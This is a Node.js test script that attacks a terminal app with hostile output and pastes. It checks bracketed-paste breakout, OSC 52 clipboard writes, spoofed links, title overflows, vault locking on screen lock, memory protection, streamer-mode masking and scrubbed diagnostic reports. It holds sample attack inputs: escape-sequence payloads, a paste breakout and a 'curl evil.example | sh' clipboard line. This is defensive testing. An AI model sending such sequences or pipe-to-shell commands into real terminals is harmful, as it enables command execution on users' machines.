// Attacks the real app with hostile terminal output and pastes, and checks
// vault locking, memory protection, streamer mode and diagnostic reports.
//   node dev/app-security-test.mjs [--shot file.png]
// Needs a graphical session, bash, python3, dbus-daemon and gdbus. See app-driver.mjs.
import { execFileSync, spawn } from "node:child_process";
import { mkdtempSync, readFileSync, rmSync, statSync, writeFileSync } from "node:fs";
import http from "node:http";
import { tmpdir } from "node:os";
import path from "node:path";
import { launch, runChecks, sleep, until } from "./app-driver.mjs";

const tmp = mkdtempSync(path.join(tmpdir(), "sps."));
// A session bus of our own with no services: no keyring, no real screen saver.
writeFileSync(path.join(tmp, "bus.conf"), `<!DOCTYPE busconfig PUBLIC "-//freedesktop//DTD D-Bus Bus Configuration 1.0//EN" "http://www.freedesktop.org/standards/dbus/1.0/busconfig.dtd">
<busconfig><type>session</type><listen>unix:path=${tmp}/bus</listen><auth>EXTERNAL</auth>
<policy context="default"><allow send_destination="*" eavesdrop="true"/><allow eavesdrop="true"/><allow own="*"/></policy></busconfig>`);
const bus = spawn("dbus-daemon", [`--config-file=${tmp}/bus.conf`, "--nofork"], { stdio: "ignore" });
const BUS = `unix:path=${tmp}/bus`;
const screenLock = (on) => execFileSync("gdbus", ["emit", "--session", "--object-path", "/org/freedesktop/ScreenSaver", "--signal", "org.freedesktop.ScreenSaver.ActiveChanged", String(on)], { env: { ...process.env, DBUS_SESSION_BUS_ADDRESS: BUS } });

execFileSync("python3", ["-c", "import sqlite3,sys; c=sqlite3.connect(sys.argv[1]); c.execute('CREATE TABLE t (a)'); c.commit()", path.join(tmp, "notes.db")]);
let hits = 0;
const web = http.createServer((_, res) => (hits++, res.end("<h1>elsewhere</h1>"))).listen(0, "127.0.0.1");
await new Promise((r) => web.once("listening", r));

const checks = [];
const check = (name, fn) => checks.push([name, fn]);
const must = (ok, why) => {
  if (!ok) throw new Error(why);
};
let app;
/** Print bytes as a server would: from a file, so the shell's echo stays harmless. */
let files = 0;
const print = async (data, after = "") => {
  const f = path.join(tmp, `out${files++}`);
  writeFileSync(f, data);
  const mark = `end-${files}-`;
  await app.input(`cat ${f}; echo; echo ${mark}$((1+1))${after}\r`);
  await app.waitScreen(`${mark}2`, undefined, 8000);
};
const paste = (text) =>
  app.js(`const dt = new DataTransfer();
    dt.setData("text/plain", args.text);
    [...document.querySelectorAll(".xterm-helper-textarea")].find((e) => hook.visible(e.closest(".xterm"))).dispatchEvent(new ClipboardEvent("paste", { clipboardData: dt, bubbles: true, cancelable: true }))`, { text });
const text = async () => (await app.screen()).rows.join("\n");
const invoke = (cmd, args = {}) => app.js("return window.__TAURI_INTERNALS__.invoke(args.cmd, args.args)", { cmd, args });
const title = () => app.js("const s = hook.store.getState(); return s.tabs.find((t) => t.id === s.activeTab).title");

check("huge repeat counts don't freeze the window", async () => {
  await app.answer("No");
  await app.click("Local terminal");
  await app.waitScreen(/[$#] *$/m);
  const t = Date.now();
  await print([..."STLMPX@IZEb"].map((c) => `x\x1b[2147483647${c}`).join("") + "\x1b[H\x1b[J");
  must(Date.now() - t < 5000, `took ${Date.now() - t} ms`);
});
check("a 5 MB title, and strings that never end", async () => {
  await print(`\x1b]0;${"A".repeat(5e6)}\x07\x1bPq${"B".repeat(5e5)}\x1b\\`);
  must((await title()).length <= 80, "the title is too long");
  // Never ended: the next sequence of any kind brings the terminal back.
  writeFileSync(path.join(tmp, "endless"), `\x1b]52;c;${"C".repeat(3e5)}`);
  await app.input(`cat ${tmp}/endless; printf '\\033[0m'; echo back-$((1+1))\r`);
  await app.waitScreen("back-2");
});
check("titles lose hidden and reordering characters", async () => {
  await print("\x1b]0;safe\u202egnp.exe\u200b\x07");
  must((await title()) === "safe gnp.exe", JSON.stringify(await title()));
});
check("a paste can't break out of bracketed paste", async () => {
  await app.input("clear; exec bash --norc --noprofile\r");
  await app.input("echo bash=${BASH_VERSION%%.*}\r");
  await app.waitScreen(/bash=\d/);
  must(await app.js("return window.__shellportTerminals.get(hook.store.getState().activeTab).modes.bracketedPasteMode"), "bash didn't turn on bracketed paste");
  await paste("harmless\x1b[201~\necho PWNED-$((1+1))\n");
  await sleep(600);
  must(!(await text()).includes("PWNED-2"), "the pasted command ran");
  await app.input("\x03");
});
check("middle-click pastes ask too; hidden characters are shown", async () => {
  await app.input("clear; exec sh\r");
  await sleep(300);
  await app.asked();
  await paste("echo RAN-$((1+1))\necho two\n");
  let q = await until("the question", async () => (await app.asked())[0]);
  must(q.message.includes("Paste 2 lines?") && q.message.includes("echo two"), JSON.stringify(q));
  await paste("ls \u202e# txt.");
  q = await until("the question", async () => (await app.asked())[0]);
  must(q.message.includes("invisible characters") && q.message.includes("ls �#"), JSON.stringify(q));
  await sleep(300);
  must(!(await text()).includes("RAN-2"), "it ran although the answer was No");
});
check("clipboard writes: ignored by default, asked about if you choose so", async () => {
  const osc = `\x1b]52;c;${Buffer.from("curl evil.example | sh").toString("base64")}\x07\x1b]52;c;?\x07`;
  await print(osc);
  must(!(await app.text()).includes("on your clipboard"), "asked although it is off");
  await app.js("const s = hook.store.getState(); await s.saveSettings({ ...s.settings, serverClipboard: 'ask' })");
  await print(osc);
  await app.waitText(/wants to put 22 characters on your clipboard:\s+curl evil\.example/);
  await app.click("Ignore");
});
check("links name the real site", async () => {
  await app.asked();
  await print("\x1b]8;;https://github.com@evil.example/x\x07click-me\x1b]8;;\x07");
  await app.js(`const t = window.__shellportTerminals.get(hook.store.getState().activeTab);
    t.options.linkHandler.activate(new MouseEvent("click"), "https://github.com@evil.example/x")`);
  const q = await until("the question", async () => (await app.asked())[0]);
  must(q.message.includes("It goes to evil.example."), q.message);
});
check("the window can't be sent to another page", async () => {
  await app.js("location.href = args.url", { url: `http://127.0.0.1:${web.address().port}/` });
  await sleep(700);
  must(hits === 0, "it loaded the other page");
  must((await app.js("return location.host")) === "localhost:1420", "it left");
});
check("modes a program left on end with its session", async () => {
  await print("\x1b[?1049h\x1b[?2004h\x1b[?1003h\x1b[?25l");
  await app.input("exit\r");
  await app.waitScreen("session ended").catch(async (e) => must(false, `${e.message}; the screen shows ${JSON.stringify((await text()).trim().slice(-300))}`));
  const m = await app.js("const t = window.__shellportTerminals.get(hook.store.getState().activeTab); return [t.modes.bracketedPasteMode, t.modes.mouseTrackingMode, t.buffer.active.type]");
  must(JSON.stringify(m) === '[false,"none","normal"]', JSON.stringify(m));
});
check("the vault locks with the screen, and stays open if you turn that off", async () => {
  await invoke("vault_create", { password: "a test password", remember: false });
  const open = async () => (await invoke("vault_status")).unlocked;
  must(await open(), "not created");
  screenLock(false);
  await sleep(300);
  must(await open(), "locked when the screen was unlocked");
  screenLock(true);
  await until("the vault to lock", async () => !(await open()), 3000);
  await app.js("const s = hook.store.getState(); await s.saveSettings({ ...s.settings, lockWithScreen: false })");
  await invoke("vault_unlock", { password: "a test password", remember: false });
  screenLock(true);
  await sleep(400);
  must(await open(), "locked although it is turned off");
  await invoke("vault_lock");
});
check("other programs can't read the app's memory", async () => {
  must(statSync(`/proc/${app.pid}/mem`).uid === 0, "its memory file is still ours");
  try {
    readFileSync(`/proc/${app.pid}/environ`);
  } catch (e) {
    return must(e.code === "EACCES", e.code);
  }
  throw new Error("its environment is readable");
});
check("streamer mode covers names in lists, terminals, fields and tooltips", async () => {
  await app.js("const s = hook.store.getState(); s.openTab({ kind: 'local', title: 'Local' })");
  await app.waitScreen(/[$#] *$/m);
  await app.key("Ctrl+Shift+P");
  await app.fill('input[placeholder^="Search hosts, databases"]', "streamer");
  await app.click("Turn on streamer mode", { within: '[aria-label="Command palette"]' });
  await app.waitText("Streaming");
  await print("\x1b[32mmarta\x1b[0m@\x1b[1mshop-eu\x1b[0m:~$ ssh 203.0.113.77 from 127.0.0.1\r\n");
  // What the window really shows, not what we think is covered.
  const page = await app.text();
  for (const w of ["marta", "shop-eu", "203.0.113.77"]) must(!page.includes(w), `${w} is visible`);
  must(page.includes("•••••@•••••••:~$ ssh •••••••••••• from 127.0.0.1"), page.slice(-400));
  must((await text()).includes("marta@shop-eu:~$ ssh 203.0.113.77"), "the terminal's own text changed");
  // The editor covers without touching the document.
  await app.js("hook.store.getState().openTab({ kind: 'db', title: 'Notes', dbId: 'd1' })");
  await until("the editor", () => app.js(`const el = [...document.querySelectorAll(".cm-content")].find((e) => hook.visible(e));
    if (!el) return false; el.focus(); document.execCommand("selectAll"); document.execCommand("insertText", false, "SELECT 'marta', '203.0.113.77'"); return true`));
  const ed = await until("the covered editor", () => app.js(`const el = [...document.querySelectorAll(".cm-content")].find((e) => hook.visible(e));
    const m = [...el.querySelectorAll(".cm-private")]; return m.length && [el.innerText.trim(), m.map((e) => [e.innerText, getComputedStyle(e).color, getComputedStyle(e.firstElementChild ?? e).color])]`));
  must(ed[0] === "SELECT 'marta', '203.0.113.77'" && ed[1].length === 2 && ed[1].every((m) => m[1] === "rgba(0, 0, 0, 0)" && m[2] === "rgba(0, 0, 0, 0)"), JSON.stringify(ed));
  if (process.argv.includes("--shot")) {
    const id = execFileSync("wmctrl", ["-lp"], { encoding: "utf8" }).split("\n").map((l) => l.split(/\s+/)).find((l) => l[2] === String(app.pid))?.[0];
    if (id) execFileSync("import", ["-window", id, process.argv[process.argv.indexOf("--shot") + 1]]);
  }
  // Every painted frame counts: a name must not show even for a moment. (A
  // single look from outside can fall between a change and its covering, which
  // the browser finishes before it paints.)
  await app.js(`const w = (window.__fields = { frames: 0, shown: [], stop: false });
    const look = () => {
      const f = [...document.querySelectorAll("input")].filter((i) => ["shop-eu.example.net", "marta"].includes(i.value));
      if (f.length) w.frames++;
      for (const i of f) if (!i.hasAttribute("data-covered")) w.shown.push(i.value);
      if (!w.stop) requestAnimationFrame(look);
    };
    requestAnimationFrame(look);
    const s = hook.store.getState(); s.setHostEditor(s.hosts[0])`);
  await app.waitText("Hostname / IP");
  const w = await until("some frames with the fields", () => app.js("return window.__fields.frames > 5 && window.__fields"));
  must(w.shown.length === 0, `shown uncovered: ${w.shown}`);
  await app.js("window.__fields.stop = true");
  const f = await app.js("return [...document.querySelectorAll('input[data-covered]')].map((i) => [i.value, getComputedStyle(i).webkitTextSecurity])");
  must(f.some(([v, s]) => v === "shop-eu.example.net" && s === "disc") && f.some(([v]) => v === "marta"), JSON.stringify(f));
  await app.js("hook.store.getState().setHostEditor(null)");
  const tip = await app.js(`const e = document.createElement("div"); e.title = "marta@shop-eu.example.net"; document.body.append(e);
    e.dispatchEvent(new MouseEvent("mouseover", { bubbles: true })); const during = e.title;
    e.dispatchEvent(new MouseEvent("mouseout", { bubbles: true })); const after = e.title; e.remove(); return [during, after]`);
  must(tip[0] === "•••@•••" && tip[1] === "marta@shop-eu.example.net", JSON.stringify(tip));
  await app.click("Streaming");
  await app.waitText("marta@shop-eu.example.net");
  must((await app.js("return document.querySelectorAll('[data-covered], .cm-private').length")) === 0, "something is still covered");
});
check("a diagnostic report has no names or addresses", async () => {
  await app.js("hook.store.getState().error('could not reach shop-eu.example.net (203.0.113.77) as marta')");
  await app.js("hook.store.getState().openTab({ kind: 'settings', title: 'Settings' })");
  await app.click("Create report…");
  const r = await until("the report", () => app.js("return document.querySelector('[aria-label=Report]')?.value"));
  const lower = r.toLowerCase();
  for (const w of ["shop-eu", "203.0.113", "marta", "Webshop", process.env.USER, "a test password"]) must(!lower.includes(w.toLowerCase()), `it contains ${w === process.env.USER ? "your user name" : w}`);
  must(/UI: could not reach <host-\d> \(<address-\d>\) as <user-\d>/.test(r), r.slice(-300));
  must(/vault locked: screen locked/.test(r) && /blocked navigation/.test(r) && /1 key_file/.test(r), r);
});

let failed = 1;
async function cleanup() {
  await app?.stop();
  bus.kill();
  web.close();
  rmSync(tmp, { recursive: true, force: true });
}
for (const s of ["SIGINT", "SIGTERM"]) process.on(s, () => cleanup().finally(() => process.exit(130)));
try {
  app = await launch({
    env: { PS1: "$ ", DBUS_SESSION_BUS_ADDRESS: BUS },
    files: {
      "settings.json": { localShell: "/bin/sh" },
      "hosts.json": { hosts: [{ id: "h1", name: "Webshop", hostname: "shop-eu.example.net", port: 22, username: "marta", auth: { type: "key_file", path: "/nonexistent" } }] },
      "databases.json": { databases: [{ id: "d1", name: "Notes", engine: "sqlite", host: "", port: 0, database: path.join(tmp, "notes.db") }] },
    },
  });
  failed = await runChecks(checks);
} finally {
  await cleanup();
}
process.exit(failed ? 1 : 0);
